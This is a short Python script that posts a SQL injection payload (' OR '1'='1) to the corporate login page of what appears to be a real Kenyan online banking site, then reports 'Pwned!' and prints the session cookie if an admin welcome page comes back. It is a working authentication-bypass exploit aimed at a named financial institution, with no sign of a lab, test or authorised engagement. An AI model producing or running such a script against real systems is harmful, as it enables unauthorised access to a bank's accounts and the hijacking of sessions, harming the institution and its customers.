import requests

# Replace with your target URL
url = "https://e-bank.mebkenya.com/corporate/login.asp"

# Crafted payload to bypass authentication
data = {
    "username": "' OR '1'='1",  # Classic true condition
    "password": "dontcare",
    "submit": "Login"
}

# Send the request
session = requests.Session()
response = session.post(url, data=data)

# Check if bypass succeeded
if "Welcome admin" in response.text:
    print("Pwned! Authentication bypassed.")
    print("Session cookie:", session.cookies.get_dict())
else:
    print("Failed. Try another payload.")
